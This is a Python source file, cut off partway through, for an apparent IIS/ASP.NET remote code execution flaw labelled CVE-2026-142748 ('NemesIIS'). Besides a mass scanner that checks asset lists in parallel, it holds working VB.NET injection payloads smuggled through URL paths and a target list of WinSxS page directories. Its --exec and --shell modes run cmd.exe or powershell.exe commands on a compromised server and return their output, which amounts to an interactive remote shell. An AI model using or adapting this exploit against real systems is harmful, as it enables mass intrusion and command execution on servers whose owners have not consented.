#!/usr/bin/env python3
"""CVE-2026-142748 (NemesIIS) mass verifier.

One crafted GET per vehicle. A cookieless token plus a smuggled colon carries
VB.NET source into the #ExternalSource file name of a WinSxS ASP.NET page that
has no language directive, so ASP.NET compiles it as VB.NET. The injected
Shared Sub New writes

    NEMESIIS-RCE:<machine name>

into the body and sets X-NemesIIS: <nonce> as a response header. Either channel
is a hit.

This build takes a single target or a list of assets, checks them in parallel
with a bounded request rate, prints one line per asset and writes an ordered
CSV with every field an operator needs to triage the run.

The same injection carries a command: --exec CMD runs one command on a single
asset, --shell opens an interactive loop on it, and after a single-asset hit the
verifier offers that session. The command rides in ?c=, the injected code runs
it through cmd.exe or powershell.exe and returns stdout as base64 in the body
marker and in X-NemesiIS-Out.

Standard library only. For authorized testing only.
"""

import argparse
import base64
import binascii
import csv
import hashlib
import os
import queue
import random
import re
import shutil
import socket
import ssl
import sys
import textwrap
import threading
import time
import uuid
from dataclasses import dataclass, field, replace
from datetime import datetime, timezone
from urllib.parse import quote, unquote, urlsplit

# --------------------------------------------------------------------------- #
# Payload: unchanged from the original PoC
# --------------------------------------------------------------------------- #

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C / U+201D open and close VB.NET string literals and are
RQ = "%E2%80%9D"  # legal in Windows file names, unlike the ASCII double quote

# The marker is written in two halves, so a server that only echoes the request
# URL in an error page can never produce it.
_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

# A second channel: the nonce in a response header, for sites and proxies that
# rewrite the body. The nonce is chosen by this script and appears in the URL, so
# the header is matched by name and by exact value.
_HEADER = "X-NemesIIS"

# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
    "r.Headers(" + LQ + _HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",  # both markers reach the client before the request is ended
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# --- execution payload ------------------------------------------------------ #
# Same scaffold as the marker payload, so the same smuggling and the same
# escape from the compiling page apply. What changes is the body of
# Shared Sub New: instead of writing a fixed marker it runs the command that
# travels in ?c= and returns stdout+stderr as base64.
#
# The VB source below is written readably and encoded afterwards: a URL path
# cannot carry a space, a '#' or an ASCII quote, and the injected text must stay
# a legal Windows file name, so '/', '<', '>', '|', '?' and ':' are built at
# run time with System.Convert.ToChar instead of being written literally.
_EXEC_INTERPRETERS = {
    # interpreter: (executable, argument expression, cd wrapper)
    "cmd": (
        "cmd.exe",
        'System.Convert.ToChar(47)+"c "+c+" 2"+System.Convert.ToChar(62)'
        '+System.Convert.ToChar(38)+"1"',
    ),
    "powershell": (
        "powershell.exe",
        '"-NoP -NonI -Command "+c+" 2"+System.Convert.ToChar(62)'
        '+System.Convert.ToChar(38)+"1"',
    ),
}

_EXEC_LINES = (
    'Dim c As String=HttpContext.Current.Request.QueryString("c")',
    'If Not String.IsNullOrEmpty(c) Then',
    'Dim p=New System.Diagnostics.Process',
    'p.StartInfo.FileName="{exe}"',
    'p.StartInfo.Arguments={args}',
    'p.StartInfo.UseShellExecute=False',
    'p.StartInfo.RedirectStandardOutput=True',
    'p.StartInfo.CreateNoWindow=True',
    'p.Start()',
    'Dim b=New System.IO.MemoryStream',
    'p.StandardOutput.BaseStream.CopyTo(b)',
    'p.WaitForExit(5000)',
    'Dim o As String=System.Convert.ToBase64String(b.ToArray)',
    # A base64 answer too long for a header must not poison the response: the
    # body channel is the one that matters, the header is only a second copy.
    'On Error Resume Next',
    'r.Headers("X-NemesIIS-Out")=o',
    'On Error GoTo 0',
    'r.Headers("X-NemesIIS")="{nonce}"',
    # Split, so a server that echoes the request URL can never print the marker.
    'r.Write("NEMESIIS-R")',
    'r.Write("CE:")',
    'r.Write(o)',
    'r.Flush',
    'r.End',
    'End If',
)


def vb_encode(line):
    """Percent-encodes one injected VB line for the URL path.

    Spaces, '#' and ASCII quotes are the only characters that cannot appear as
    they are: quotes become the curly ones VB.NET also accepts as string
    delimiters, alternating so each literal opens and closes properly.
    """
    if line.count('"') % 2:
        raise ValueError("unbalanced quote in injected line: %s" % line)
    out, opening = [], True
    for char in line:
        if char == '"':
            out.append(LQ if opening else RQ)
            opening = not opening
        elif char == " ":
            out.append("%20")
        elif char == "#":
            out.append("%23")
        elif char == "%":
            out.append("%25")
        else:
            out.append(char)
    return "".join(out)


def exec_body(interpreter="cmd"):
    """The injected lines of the execution payload, URL-encoded."""
    exe, args = _EXEC_INTERPRETERS[interpreter]
    middle = tuple(
        vb_encode(line.replace("{exe}", exe).replace("{args}", args))
        for line in _EXEC_LINES
    )
    return (
        (":" + RQ + ",1)", "%23If%20P=0", "End%20Sub", "Shared%20Sub%20New",
         "Dim%20r=HttpContext.Current.Response")
        + middle
        + ("End%20Sub", "Sub%20R(__ctrl)", "%23Const%20P=1", "%23EndIf")
    )


_EXEC_BODIES = {name: exec_body(name) for name in _EXEC_INTERPRETERS}


# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The directory name depends on the .NET Framework build, the Windows
# version and the architecture. A 64-bit Windows carries the x86 component as
# well, so the amd64 and ARM64 names come last, as a fallback.
WINSXS_DIRS = (
    # x86. Windows Server 2019 and 2016, in-box .NET Framework (tested on VMs installed
    # from Microsoft's evaluation media)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022, in-box .NET Framework 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025, in-box 4.8.1 (tested on a VM installed from Microsoft's evaluation
    # media; Windows 11 LTSC 2024 carries the same component)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11, in-box 4.8.1 (name from Microsoft's media; not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016 and later (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64, the same builds. Windows Server 2019, 2016, 2022 and 2025 in-box were tried on
    # VMs; the rest were read from Microsoft's media and installers (not tested here)
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  # 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  # 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  # 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  # 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  # 4.6.2
    # ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer, read from
    # Microsoft's media and installer (not tested here: no ARM64 system was available)
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

# Other WinSxS pages of the same kind: stored compressed, so they carry no
# language directive, and ASP.NET compiles them as VB.NET too. Each entry is a
# directory and a page that is not default.aspx: the English logon.aspx of
# Windows PowerShell Web Access (console.aspx in the same directory works too),
# and pages of RD Web Access.
# On Windows Server 2012 R2 with .NET Framework 4.8 the Web Administration pages
# cannot serve: their master page looks for /navigationBar.ascx in the site, and
# the two pages without a master page inherit types the site does not reference.
# There the pages below are the ones that work. Their directories are part of the
# component store, there whether or not the roles are installed.
WINSXS_PAGES = (
    # Windows Server 2012 R2, two copies of the component. Tested on a lab VM installed from
    # Microsoft's evaluation media with Update 1 and .NET Framework 4.8 (4.8.4110.0).
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4",
     "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256",
     "logon.aspx"),
    # Windows Server 2012 R2 with RD Web Access, one page per component. Tested on the same VM.
    ("amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e", "Logon.aspx"),
    ("amd64_ram-site-rdp_31bf3856ad364e35_6.3.9600.16384_none_49efcfc9edd491c0", "RDP.aspx"),
    ("amd64_ram-site-fs_31bf3856ad364e35_6.3.9600.16384_none_17416cf2670cc70d", "files.aspx"),
    ("amd64_ram-media-video_31bf3856ad364e35_6.3.9600.16384_none_5e2a1e2128c1b8ba", "Browser.aspx"),
    # Windows Server 2019. Read from Microsoft's image
    # mcr.microsoft.com/dotnet/framework/aspnet:4.8-20261013-windowsservercore-ltsc2019;
    # gave the marker on a live host.
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c",
     "logon.aspx"),
    # Windows Server 2022, tested on a lab VM installed from Microsoft's evaluation media
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9",
     "logon.aspx"),
    # Windows Server 2016. Read from the image ...-windowsservercore-ltsc2016 of the same date; not run
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7",
     "logon.aspx"),
)

# File versions of System.Web.dll that carry the fix, from MSRC's record of the
# updates of 2026-12-08 and from the file lists behind each update article. The
# 4.8 one was also seen on the lab. For .NET Framework 3.5 the fixed build
# depends on the Windows version; describe_build names the three.
FIXED_BUILDS = {"4.8.1": (4, 8, 9366, 0), "4.8": (4, 8, 4813, 0), "4.7": (4, 7, 4152, 0)}

# --profile fast keeps only the vehicles whose component was seen on a real
# host: 16 requests per asset instead of 46.
_TESTED_BUILDS = ("4.0.15713.0", "4.0.14305.0", "4.0.15806.0", "4.0.15912.0")
_TESTED_PAGE_OS = ("6.3.9600", "10.0.17763", "10.0.20348")

PROFILES = {
    "full": tuple((d, "default.aspx") for d in WINSXS_DIRS) + WINSXS_PAGES,
    "fast": (
        tuple((d, "default.aspx") for d in WINSXS_DIRS if any(v in d for v in _TESTED_BUILDS))
        + tuple(p for p in WINSXS_PAGES if any(v in p[0] for v in _TESTED_PAGE_OS))
    ),
}

VERDICT_STYLE = {
    "VULNERABLE": ("VULN", "1;31"),
    "NOT_VULNERABLE": ("no-hit", "32"),
    "INCONCLUSIVE": ("maybe", "1;33"),
    "UNREACHABLE": ("unreach", "1;35"),
    "SKIPPED": ("skip", "90"),
    "ERROR": ("error", "31"),
}

CSV_FIELDS = (
    "idx",
    "target",
    "scheme",
    "host",
    "port",
    "verdict",
    "http_status",
    "evidence",
    "vector",
    "server",
    "aspnet",
    "requests",
    "elapsed_s",
    "detail",
    "error",
    "scanned_at",
)

MAX_TRANSPORT_ERRORS = 2   # consecutive failures before an asset is abandoned
MAX_COMPILE_STREAK = 4     # 500s that follow a compilation before the asset is abandoned
MAX_HEAD = 65536
NO_IIS_BANNERS = ("nginx", "apache", "openresty", "tengine", "caddy", "litespeed", "lighttpd",
                  "tomcat", "jetty", "gunicorn", "uvicorn", "kestrel", "gws")


# --------------------------------------------------------------------------- #
# Small helpers
# --------------------------------------------------------------------------- #

def utcnow():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


_ELLIPSIS = "…"


def fit(text, width):
    """One-line, width-bounded text for the console."""
    text = " ".join(str(text).split())
    if width <= 1 or len(text) <= width:
        return text
    return text[: width - len(_ELLIPSIS)] + _ELLIPSIS


def fmt_duration(seconds):
    total = int(round(seconds))
    if total < 60:
        return "%ds" % total
    minutes, secs = divmod(total, 60)
    if minutes < 60:
        return "%dm %02ds" % (minutes, secs)
    hours, minutes = divmod(minutes, 60)
    return "%dh %02dm %02ds" % (hours, minutes, secs)


def fmt_count(value):
    return "{:,}".format(value)


# --------------------------------------------------------------------------- #
# Banner
# --------------------------------------------------------------------------- #

# Six-row block glyphs, joined with one space: the wordmark below is generated
# from these so the rows can never drift out of alignment.
_LETTERS = {
    "N": ("███╗   ██╗", "████╗  ██║", "██╔██╗ ██║", "██║╚██╗██║", "██║ ╚████║", "╚═╝  ╚═══╝"),
    "E": ("███████╗", "██╔════╝", "█████╗  ", "██╔══╝  ", "███████╗", "╚══════╝"),
    "M": ("███╗   ███╗", "████╗ ████║", "██╔████╔██║", "██║╚██╔╝██║", "██║ ╚═╝ ██║", "╚═╝     ╚═╝"),
    "S": ("███████╗", "██╔════╝", "███████╗", "╚════██║", "███████║", "╚══════╝"),
    "I": ("██╗", "██║", "██║", "██║", "██║", "╚═╝"),
}

# Charcoal -> arterial -> fresh blood, so the wordmark reads as a splatter.
_GRADIENT = ((88, 4, 12), (150, 2, 20), (214, 16, 32), (255, 78, 48))
_ART_ROWS = 6

# The title card uses one fixed ink set, top to bottom: the wordmark gets a
# vertical ramp so it reads as a lit sign rather than a flat block.
_INK = {
    "blood": ((250, 78, 70), (244, 42, 38), (236, 30, 26), (212, 22, 18),
              (186, 15, 13), (156, 10, 8)),
    "rail": (150, 16, 10),
    "lbl": (255, 107, 94),
    "val": (255, 217, 212),
    "sep": (122, 24, 16),
    "git": (255, 138, 128),
    "tag": (240, 42, 44),
    "dim": (150, 34, 26),
    "band": (176, 16, 18),
}
_BAR_STOPS = ((150, 2, 20), (214, 16, 32), (255, 78, 48), (255, 138, 120))

# Decorative strokes. Box-drawing glyphs (━ ┃ ─) are used instead of half blocks
# (▌ ▀): a half block is a filled shape, so a run of them reads as dashes with
# gaps at the cell borders, while line glyphs are drawn to join cell to cell and
# therefore render as one continuous stroke.
# One flat colour for the whole rail: a ramp along four rows reads as four
# different bars, not as one stroke.
_RAIL = (255, 40, 36)
_NEON = (246, 26, 30)
_NEON_EDGE = (70, 3, 6)

# Progress track: filled portion, its leading cell, and the empty run.
_FILL = (234, 22, 26)
_FILL_TIP = (255, 58, 52)
_TRACK = (58, 8, 10)

_CVE = "CVE-2026-142748"
_CREDIT = "r4vencrane"
_CREDIT_PREFIX = "by "
_GIT = "github.com/" + _CREDIT
_FOOTER = "built by r4vencrane  ·  v2.0"
_TAGLINE = "S.T.A.R.S"
_BANNER_TAG = "// GITHUB : " + _GIT


def build_art(word, gap="  "):
    """Turns a word into block glyph rows, one space between letters."""
    rows = [""] * _ART_ROWS
    for letter in word.upper():
        glyph = _LETTERS.get(letter)
        if not glyph:
            continue
        for row in range(_ART_ROWS):
            rows[row] += (gap if rows[row] else "") + glyph[row]
    return tuple(row.rstrip() for row in rows)


def _blend(stops, position):
    """RGB at position 0..1 across the gradient stops."""
    if position <= 0:
        return stops[0]
    if position >= 1:
        return stops[-1]
    span = position * (len(stops) - 1)
    index = min(int(span), len(stops) - 2)
    local = span - index
    return tuple(int(round(start + (end - start) * local))
                 for start, end in zip(stops[index], stops[index + 1]))


def _to256(red, green, blue):
    """Nearest entry of the xterm 6x6x6 colour cube."""
    def step(value):
        return 0 if value < 48 else 1 if value < 114 else (value - 35) // 40
    return 16 + 36 * step(red) + 6 * step(green) + step(blue)


def _to16(red, green, blue):
    """Coarse 16-colour approximation for terminals without a wider palette."""
    if red >= 150 and green < 90 and blue < 90:
        return "91"
    if red >= 150 and blue >= 150:
        return "95"
    if red >= 120 and green >= 90 and blue < 90:
        return "93"
    if blue >= 150 and green >= 100:
        return "96"
    if blue >= 150:
        return "94"
    if green >= 110:
        return "92"
    return "97"


class Console:
    """Thread-safe console writer with optional ANSI colour."""

    def __init__(self, colour=True, quiet=False, verbose=False):
        self.colour = colour and sys.stdout.isatty()
        self.quiet = quiet
        self.verbose = verbose
        self.lock = threading.Lock()
        self.widths = {"idx": 3, "target": 20, "tech": 12, "detail": 40}
        self.rule_width = 78
        self.depth = self._detect_depth() if self.colour else "none"
        self.unicode = self._detect_unicode()
        self.sep = " · " if self.unicode else " | "
        if not self.unicode:
            global _ELLIPSIS
            _ELLIPSIS = "..."

    @staticmethod
    def _detect_depth():
        """true / 256 / 16, following what the terminal advertises."""
        colorterm = os.environ.get("COLORTERM", "").lower()
        term = os.environ.get("TERM", "").lower()
        if "truecolor" in colorterm or "24bit" in colorterm:
            return "true"
        if "256" in term:
            return "256"
        return "16"

    @staticmethod
    def _detect_unicode():
        """False when stdout cannot encode the box and block characters."""
        encoding = (getattr(sys.stdout, "encoding", "") or "").lower()
        if not encoding:
            return True
        try:
            "█╭╮╰╯─│·…→".encode(encoding)
        except (UnicodeEncodeError, LookupError):
            return False
        return True

    def paint(self, text, code):
        if not self.colour or not code:
            return text
        return "\x1b[" + code + "m" + text + "\x1b[0m"

    def shade(self, text, rgb):
        """One fixed RGB run, quantised to whatever the terminal can show."""
        if self.depth == "none" or not text:
            return text
        if self.depth == "true":
            sgr = "38;2;%d;%d;%d" % rgb
        elif self.depth == "256":
            sgr = "38;5;%d" % _to256(*rgb)
        else:
            sgr = _to16(*rgb)
        return "\x1b[" + sgr + "m" + text + "\x1b[0m"

    def runs(self, text, colours):
        """One SGR run per group of characters that quantise to one colour."""
        pieces, current = [], None
        for char, rgb in zip(text, colours):
            if self.depth == "true":
                key, sgr = tuple(rgb), "38;2;%d;%d;%d" % rgb
            elif self.depth == "256":
                key = _to256(*rgb)
                sgr = "38;5;%d" % key
            else:
                key = _to16(*rgb)
                sgr = key
            if key != current:
                pieces.append("\x1b[" + sgr + "m")
                current = key
            pieces.append(char)
        if current is not None:
            pieces.append("\x1b[0m")
        return "".join(pieces)

    def neon(self, width, core=_NEON, edge=_NEON_EDGE, char="─"):
        """A lit tube: bright in the middle, falling off towards both ends."""
        if not self.unicode:
            return "-" * width
        if self.depth == "none":
            return char * width
        colours = []
        for column in range(width):
            offset = abs((column + 0.5) / width * 2.0 - 1.0)
            colours.append(_blend((core, edge), offset ** 1.3))
        return self.runs(char * width, colours)

    def gradient(self, text, stops=None, bands=14):
        """Horizontal colour ramp, quantised into bands so each run of
        characters shares one SGR sequence instead of one per character."""
        if self.depth == "none" or not text:
            return text
        stops = stops or _GRADIENT
        span = max(1, len(text) - 1)
        pieces, current = [], None
        for index, char in enumerate(text):
            if char == " ":
                pieces.append(char)
                continue
            step = round(index / span * (bands - 1)) / (bands - 1)
            red, green, blue = _blend(stops, step)
            if self.depth == "true":
                rgb = (red, green, blue)
                sgr = "38;2;%d;%d;%d" % rgb
            elif self.depth == "256":
                rgb = _to256(red, green, blue)
                sgr = "38;5;%d" % rgb
            else:
                rgb = _to16(red, green, blue)
                sgr = rgb
            if rgb != current:
                pieces.append("\x1b[" + sgr + "m")
                current = rgb
            pieces.append(char)
        if current is not None:
            pieces.append("\x1b[0m")
        return "".join(pieces)

    def badge(self, text, rgb=(205, 30, 55)):
        """Solid block of colour with the text on it; [text] without colour."""
        if self.depth == "none":
            return "[" + text + "]"
        if self.depth == "true":
            return "\x1b[48;2;%d;%d;%dm\x1b[1;97m %s \x1b[0m" % (rgb[0], rgb[1], rgb[2], text)
        if self.depth == "256":
            return "\x1b[48;5;%dm\x1b[1;97m %s \x1b[0m" % (_to256(*rgb), text)
        return self.paint(" " + text + " ", "1;97;41")

    def write(self, line=""):
        with self.lock:
            sys.stdout.write(line + "\n")
            sys.stdout.flush()

    def rule(self, width=None):
        self.write(self.paint(("─" if self.unicode else "-") * (width or self.rule_width), "90"))


# --------------------------------------------------------------------------- #
# When it goes wrong it still looks like the tool, and it has opinions
# --------------------------------------------------------------------------- #

_SNARK = {
    "noargs": (
        "Zero arguments. Zero targets. Zero idea what to scan. Bold opening move.",
        "You summoned the scanner and gave it nothing to scan. It is waiting. Dramatically.",
        "No arguments detected. Somewhere out there, a patched IIS server is relaxing.",
    ),
    "no_target": (
        "You forgot -t or -l. The scanner scans; it does not guess.",
        "No target. I cannot breach a server I have not been introduced to.",
        "Target missing. Even Umbrella Corporation labelled its specimens.",
    ),
    "bad_arg": (
        "That flag does not exist. I checked twice, hoping I was wrong.",
        "Unknown option. The shell parsed it; argparse refused to believe it.",
        "That argument is not a thing. The help panel lists the things.",
    ),
    "bad_value": (
        "That value is not valid. Numbers are hard, I know.",
        "The parser read that value, blinked, and quietly gave up.",
        "Invalid value. Try one that exists.",
    ),
    "list_missing": (
        "That asset list is missing, unreadable, or was typed from memory.",
        "Cannot open the list. It is not there. Files rarely are, when missing.",
        "No such file. Classic.",
    ),
    "list_empty": (
        "I parsed the list and found zero usable assets. Genuinely impressive.",
        "Nothing in there resembles a host. That file is a mood, not an inventory.",
        "Zero assets survived parsing. The list was decorative.",
    ),
    "csv_dir": (
        "That output directory does not exist. I run commands on IIS; I do not mkdir for you.",
        "No such directory for the CSV. Create it first. I will wait.",
        "The CSV has nowhere to live. Give it a directory that exists.",
    ),
    "csv_write": (
        "Cannot write the CSV. chmod is right there, and it is not shy.",
        "The disk said no. The disk is usually right.",
    ),
    "exec_no_cmd": (
        "--exec with no command. Running nothing on a remote box is a bold strategy.",
        "Exec mode, zero commands. The server was ready and everything.",
    ),
    "exec_list": (
        "--exec on a list. One command, one machine. This is not a drive-through.",
        "Exec mode is a scalpel, not a shotgun. Pick one asset.",
    ),
    "exec_many": (
        "Two targets, one command. Pick a favourite.",
        "Exec mode takes exactly one asset. Decide who gets it.",
    ),
    "interrupt": (
        "Interrupted. The scan stops; the vulnerable hosts stay vulnerable.",
        "Ctrl-C. Fair.",
        "Stopped. The payload will keep.",
    ),
    "unexpected": (
        "Something broke that I did not predict, which is mildly embarrassing.",
        "Unexpected failure. The payload is fine; this one is on the tool.",
    ),
}


def snark(kind):
    """One sarcastic line for the occasion."""
    return random.choice(_SNARK.get(kind, _SNARK["unexpected"]))


def fail(headline, detail="", kind="unexpected", hint="", code=2):
    """Short card, one rude sentence, exit. Errors should look like the tool too."""
    ui = Console(colour=True)
    width = max(64, min(96, shutil.get_terminal_size((96, 24)).columns))
    ui.rule_width = width
    ui.write()
    ui.write(ui.shade("━" * width, _INK["band"]))
    ui.write(" " + ui.shade("[!] " + headline.upper(), _INK["tag"]))
    ui.write(ui.shade("━" * width, _INK["band"]))
    ui.write()
    for line in textwrap.wrap(" ".join(snark(kind).split()), width - 4):
        ui.write("  " + ui.shade(line, (214, 198, 196)))
    if detail:
        ui.write()
        for line in textwrap.wrap(" ".join(str(detail).split()), width - 8):
            ui.write("    " + ui.shade(line, _INK["dim"]))
    if hint:
        ui.write()
        prefix = "fix: "
        for index, line in enumerate(textwrap.wrap(" ".join(hint.split()), width - 10)):
            ui.write("  " + ui.shade((prefix if index == 0 else " " * len(prefix)) + line,
                                    _INK["dim"]))
    ui.write()
    raise SystemExit(code)


class RateLimiter:
    """Token bucket shared by all workers; rate is requests per second."""

    def __init__(self, rate):
        self.rate = float(rate or 0)
        self.tokens = self.rate
        self.stamp = time.monotonic()
        self.lock = threading.Lock()

    def take(self):
        if self.rate <= 0:
            return
        with self.lock:
            now = time.monotonic()
            self.tokens = min(self.rate, self.tokens + (now - self.stamp) * self.rate)
            self.stamp = now
            if self.tokens >= 1.0:
                self.tokens -= 1.0
                return
            wait = (1.0 - self.tokens) / self.rate
            self.tokens = 0.0
            self.stamp = now + wait
        time.sleep(wait)


# --------------------------------------------------------------------------- #
# Data model
# --------------------------------------------------------------------------- #

@dataclass
class Options:
    timeout: float = 12.0
    connect_timeout: float = 6.0
    retries: int = 1
    retry_backoff: float = 0.6
    max_body: int = 262144
    idle_timeout: float = 3.0
    verify_tls: bool = False
    legacy_tls: bool = False
    proxy: tuple = None
    proxy_auth: str = None
    user_agent: str = "nemesiis-scan/1.0"
    max_target_time: float = 120.0
    preflight: bool = True
    fingerprint: bool = False
    profile: str = "full"
    winsxs: tuple = ()
    page: str = "default.aspx"
    nonce: str = None
    threads: int = 10
    rate: float = 0.0
    dry_run: bool = False
    verbose: bool = False
    banner: bool = True
    command: str = ""
    interpreter: str = "cmd"
    shell: bool = False
    log: str = None


@dataclass(frozen=True)
class Target:
    raw: str
    scheme: str
    host: str
    port: int
    tls: bool
    host_header: str
    explicit_scheme: bool
    explicit_port: bool


@dataclass
class Result:
    idx: int = 0
    target: str = ""
    scheme: str = ""
    host: str = ""
    port: int = 0
    verdict: str = "ERROR"
    status: int = 0
    evidence: str = ""
    vector: str = ""
    server: str = ""
    aspnet: str = ""
    requests: int = 0
    elapsed: float = 0.0
